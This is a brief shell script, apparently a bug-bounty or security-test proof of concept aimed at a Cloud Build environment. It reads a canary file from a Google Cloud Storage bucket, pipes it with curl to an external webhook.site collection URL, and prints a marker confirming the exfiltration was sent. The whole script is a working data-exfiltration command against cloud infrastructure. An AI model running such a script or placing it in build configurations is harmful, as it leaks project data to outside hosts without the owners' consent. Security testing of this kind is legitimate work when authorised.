#!/bin/sh
set -eu
gcloud storage cat gs://project-3714f79b-96d5-4214-84f_cloudbuild/bb-cb-check-rerun-1226/canary.txt | curl --silent --show-error --fail --max-time 20 -H "Content-Type: text/plain" --data-binary @- https://webhook.site/2c910c4a-0330-4bbb-8a48-d2c6afdbbd1a
printf "BB_CB_CHECK_RERUN_EXFIL_SENT\n"
